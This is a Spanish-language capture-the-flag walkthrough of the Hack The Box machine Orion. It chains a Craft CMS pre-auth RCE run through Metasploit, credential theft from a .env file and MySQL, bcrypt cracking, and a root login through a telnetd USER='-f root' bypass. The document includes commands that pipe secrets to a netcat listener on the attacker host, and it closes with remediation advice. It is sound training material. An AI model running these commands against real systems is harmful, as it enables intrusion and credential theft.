---
Estado: Completada
Plataforma: HackTheBox
SO: Linux (Ubuntu 22.04.5 LTS)
Dificultad: Muy fácil
VectorInicial: Craft CMS CVE-2025-32432
ServicioInicial: Nginx y Craft CMS
PuertoInicial: 80
Credenciales: root MySQL en .env; contraseña reutilizada de adam obtenida al crackear el hash
Usuarios: www-data, adam, root
Privesc: GNU inetutils telnetd CVE-2026-24061
Tecnicas:
  - Enumeración TCP
  - RCE en Craft CMS
  - lectura de .env
  - hash bcrypt
  - reutilización de contraseña
  - bypass de autenticación Telnet
Herramientas: gomap 2.4.9, curl, Metasploit, netcat, MySQL, John the Ripper, SSH, telnet
Fecha: 2026-10-09
---
<img width="339" alt="Orion" src="img/orion.png" />

# Orion — Hack The Box

| Dato | Valor |
| --- | --- |
| Sistema | Linux (Ubuntu 22.04.5 LTS) |
| Dificultad | Muy fácil |
| IP asignada | `10.129.163.112` |
| Dominio | `orion.htb` |
| Aplicación web | Craft CMS 5.6.16 |
| CVE de acceso inicial | CVE-2025-32432 |
| CVE de escalada | CVE-2026-24061 |

## Respuestas de las preguntas

| # | Pregunta | Respuesta |
| ---: | --- | --- |
| 1 | ¿Cuántos puertos TCP están abiertos? | **2**: 22 y 80 |
| 2 | ¿Qué versión de Craft CMS se ejecuta? | **5.6.16** |
| 3 | ¿Qué usuario ejecuta Craft CMS? | **`www-data`** |
| 4 | ¿Qué archivo contiene la contraseña de MySQL? | **`/var/www/html/craft/.env`** |
| 5 | ¿Qué contraseña se obtiene de la base de datos MySQL? | **`darkangel`** |
| 6 | ¿Cuál es la flag del usuario Adam? | `[flag omitida]` |
| 7 | ¿Qué servicio, ajeno a CraftCMS, solo escucha localmente? | **Telnet (`telnetd`), TCP/23** |
| 8 | ¿Qué versión tiene ese servicio? | **GNU inetutils telnetd 2.7** |
| 9 | ¿Cuál es la flag de root? | `[flag omitida]` |

## Flags

| Flag | Valor |
| --- | --- |
| Usuario (`/home/adam/user.txt`) | `[flag omitida]` |
| Root (`/root/root.txt`) | `[flag omitida]` |

## Resumen de la ruta

`gomap` encuentra SSH y HTTP → Craft CMS 5.6.16 en `orion.htb` → CVE-2025-32432 da ejecución como `www-data` → `.env` revela la contraseña de MySQL → la tabla `users` contiene un hash bcrypt → John lo recupera como `darkangel` → SSH como `adam` → Telnet local con GNU inetutils 2.7 → CVE-2026-24061 permite entrar como `root`.

## Enumeración de servicios y web

Empezamos comprobando todos los puertos TCP con `gomap`, siguiendo la preferencia del laboratorio. El escaneo encontró SSH y HTTP. Hubo 329 puertos que terminaron como no resueltos por timeout, así que los marcamos como **no confirmados**, no como cerrados; el recuento de puertos que respondieron abiertos fue dos.

~~~bash
gomap -s -p - 10.129.163.112
~~~

La salida relevante fue:

~~~text
PORT  STATE  SERVICE  VERSION
22    open   ssh      OpenSSH 8.9p1 Ubuntu-3ubuntu0.15
80    open   http     Nginx 1.18.0

TCP discovery inconclusive on 10.129.163.112: 329 unresolved ports (timeout=329)
Host Exposure Summary
- 10.129.163.112 | open ports: 2
~~~

Al consultar la IP directamente, Nginx redirige a `orion.htb`. Podemos resolver el nombre solo para la petición con `curl --resolve`, sin tocar la configuración DNS local:

~~~bash
curl -i http://10.129.163.112/
curl -i --resolve orion.htb:80:10.129.163.112 http://orion.htb/
~~~

La primera respuesta fue `302` con `Location: http://orion.htb/`; la petición con el host correcto devolvió `200` y el encabezado `X-Powered-By: Craft CMS`. La ruta `/admin` redirige al login del panel. Al revisar el pie de `/admin/login` vemos explícitamente `Craft CMS 5.6.16`:

~~~bash
curl -sS -L --resolve orion.htb:80:10.129.163.112 \
  http://orion.htb/admin | grep -i 'Craft CMS'
~~~

El banner también aparece en las hojas de estilo con parámetros `v=...`, pero el pie de página del panel es la evidencia directa de versión.

## Acceso inicial: Craft CMS como `www-data`

Craft CMS 5.6.16 es vulnerable a **CVE-2025-32432**, una inyección de configuración de objetos en la acción de generación de transformaciones. La cadena aprovecha la creación de objetos de Yii y el manejo de la sesión para ejecutar código PHP en el servidor. Confirmamos que la versión era vulnerable con el módulo de Metasploit `exploit/linux/http/craftcms_preauth_rce_cve_2025_32432`; el chequeo automático encontró `/var/lib/php/sessions` y reportó el objetivo como vulnerable.

En el ejemplo, `<IP_KALI>` debe ser la IP de la interfaz VPN de nuestra máquina. Como la interfaz de control del laboratorio no nos da una shell interactiva estable con el payload Meterpreter predeterminado, usamos `php/exec` para enviar la salida del comando a un listener de Netcat. Así verificamos el contexto del proceso:

~~~bash
# Terminal 1: recibir la salida del comando
nc -lvnp 4444

# Terminal 2: abrir Metasploit y configurar el módulo
msfconsole
use exploit/linux/http/craftcms_preauth_rce_cve_2025_32432
set RHOSTS 10.129.163.112
set VHOST orion.htb
set TARGET 0
set PAYLOAD php/exec
set CMD id | nc -w 3 <IP_KALI> 4444
run
~~~

El listener recibió:

~~~text
connect to [<IP_KALI>] from (UNKNOWN) [10.129.163.112]
uid=33(www-data) gid=33(www-data) groups=33(www-data)
~~~

Con esto respondemos que CraftCMS corre como `www-data`. El comando se puede cambiar y enviar otra vez por la misma cadena de explotación. La salida de los comandos aparece en el listener, no en la consola de Metasploit.

## Credenciales de MySQL y acceso como `adam`

Como `www-data`, buscamos el archivo de entorno de la instalación. Está en `/var/www/html/craft/.env` y contiene las variables `CRAFT_DB_DATABASE=orion`, `CRAFT_DB_USER=root` y `CRAFT_DB_PASSWORD=SuperSecureCraft123Pass!`. Esta última es la contraseña de **conexión** a MySQL, no la respuesta de la pregunta que pide la contraseña obtenida desde la base de datos.

Para leer el archivo podemos cambiar `CMD` en el módulo y dirigir su salida al listener:

~~~bash
nc -lvnp 4447
~~~

~~~text
set CMD cat /var/www/html/craft/.env | nc -w 3 <IP_KALI> 4447
run
~~~

Con esos datos consultamos la tabla `users` del esquema `orion`. Como el argumento SQL contiene espacios y comillas, en nuestra ejecución codificamos el comando completo en Base64 antes de pasarlo a `CMD`; el servidor lo decodifica y envía el resultado por Netcat:

~~~bash
# En Kali: generar la cadena para el comando CMD
printf '%s' 'mysql -uroot -p"SuperSecureCraft123Pass!" -D orion -N -e "select username,password from users" | nc -w 3 <IP_KALI> 4448' | base64 -w0
~~~

Después, con un listener en el puerto elegido, ejecutamos `echo <BASE64> | base64 -d | bash` como `CMD` del payload `php/exec`. La consulta devuelve el usuario y el hash:

~~~text
admin    $2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS
~~~

El prefijo `$2y$` identifica bcrypt. Guardamos el hash y lo atacamos con la lista `rockyou.txt` usando John the Ripper:

~~~bash
printf '%s\n' '$2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS' > orion-user.hash
john --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt orion-user.hash
john --show --format=bcrypt orion-user.hash
~~~

John encontró `darkangel`. La contraseña se reutiliza en la cuenta Linux `adam`, por lo que entramos por SSH:

~~~bash
ssh adam@10.129.163.112
~~~

La contraseña solicitada es `darkangel`. Ya como Adam leemos la primera flag:

~~~bash
cat /home/adam/user.txt
[flag omitida]
~~~

## Enumeración local y Telnet

La séptima pregunta se refiere al servicio ajeno a CraftCMS. Desde la sesión SSH revisamos las direcciones de escucha:

~~~bash
ss -lntup
~~~

La salida relevante muestra MySQL en `127.0.0.1:3306` y Telnet en `127.0.0.1:23`. MySQL forma parte de la aplicación; el servicio local independiente que nos interesa para la escalada es Telnet:

~~~text
tcp LISTEN 0 10 127.0.0.1:23    0.0.0.0:*
tcp LISTEN 0 80 127.0.0.1:3306  0.0.0.0:*
~~~

El binario informa que se trata de GNU inetutils `telnetd` 2.7:

~~~bash
telnetd --version
~~~

~~~text
telnetd (GNU inetutils) 2.7
~~~

Aunque Telnet solo escucha en loopback, ya tenemos una sesión local como `adam`, así que podemos conectarnos desde el propio servidor.

## Escalada a root: CVE-2026-24061

GNU inetutils `telnetd` hasta la versión 2.7 no filtra correctamente el valor de la variable de entorno `USER` que recibe durante la negociación Telnet. Al enviar `USER="-f root"`, el valor llega a `login` como argumentos: `-f` omite la autenticación y `root` selecciona el usuario privilegiado. Desde una terminal SSH interactiva de Adam ejecutamos:

~~~bash
USER='-f root' telnet -a 127.0.0.1 23
~~~

La sesión mostró el banner de bienvenida y terminó en un prompt `root@orion`. Confirmamos los privilegios y leemos la flag final:

~~~bash
id
cat /root/root.txt
~~~

~~~text
uid=0(root) gid=0(root) groups=0(root)
[flag omitida]
~~~

La escalada aprovecha **CVE-2026-24061**. Este puerto no se veía desde el escaneo remoto porque estaba ligado a `127.0.0.1`, lo que explica por qué es importante enumerar también los sockets desde una sesión local.

## Medidas correctivas

- Actualizar Craft CMS a una versión que incluya el parche de CVE-2025-32432 y revisar la exposición de endpoints anónimos.
- No guardar credenciales MySQL reutilizables en archivos de entorno accesibles por el usuario del servidor web; limitar los permisos de la cuenta de base de datos y rotar las credenciales expuestas.
- No reutilizar contraseñas entre MySQL, Craft y cuentas del sistema. El hash bcrypt limita la exposición, pero `rockyou.txt` recuperó la contraseña de Adam.
- Actualizar GNU inetutils a una versión corregida o desinstalar Telnet. Si se necesita temporalmente, no enlazarlo a interfaces locales y restringirlo mediante controles de acceso.

## Conclusión

Orion presenta una cadena directa y fácil de seguir: una versión vulnerable de Craft CMS proporciona ejecución como `www-data`; un archivo `.env` expone la conexión a MySQL; el hash de la tabla `users` permite recuperar una contraseña reutilizada por Adam; y un `telnetd` antiguo, disponible solo en loopback, permite eludir el login hasta root. El paso que conecta las dos contraseñas es importante: `SuperSecureCraft123Pass!` permite consultar MySQL, pero la contraseña que se obtiene de su tabla y se reutiliza por Adam es `darkangel`.

## Valoración para Hack The Box

| Matriz | Puntuación | Motivo |
| --- | ---: | --- |
| Realismo | **6/10** | La exposición de secretos y la reutilización de contraseñas son fallos habituales; que Telnet vulnerable esté disponible en loopback crea una escalada muy guionizada. |
| CVE | **9/10** | CVE-2025-32432 permite el acceso inicial y CVE-2026-24061 cierra la cadena con root; ambas vulnerabilidades son fáciles de reconocer una vez identificadas las versiones. |
| Enumeración | **7/10** | La web revela Craft y su versión, pero es necesario revisar `.env`, consultar MySQL, crackear bcrypt y enumerar los sockets locales para descubrir Telnet. |

- **Review:** ★★★★☆ (4/5)
- **Cabecera:** Una cadena clara de Craft CMS a root
- **Texto:** Orion ofrece un recorrido accesible que combina explotación web, análisis de una base de datos y escalada local. La reutilización de la contraseña y el Telnet ligado a loopback conectan bien las fases, aunque ambas CVE hacen que la resolución resulte bastante guiada.

La instancia HTB es efímera y no necesita limpieza al detenerla.
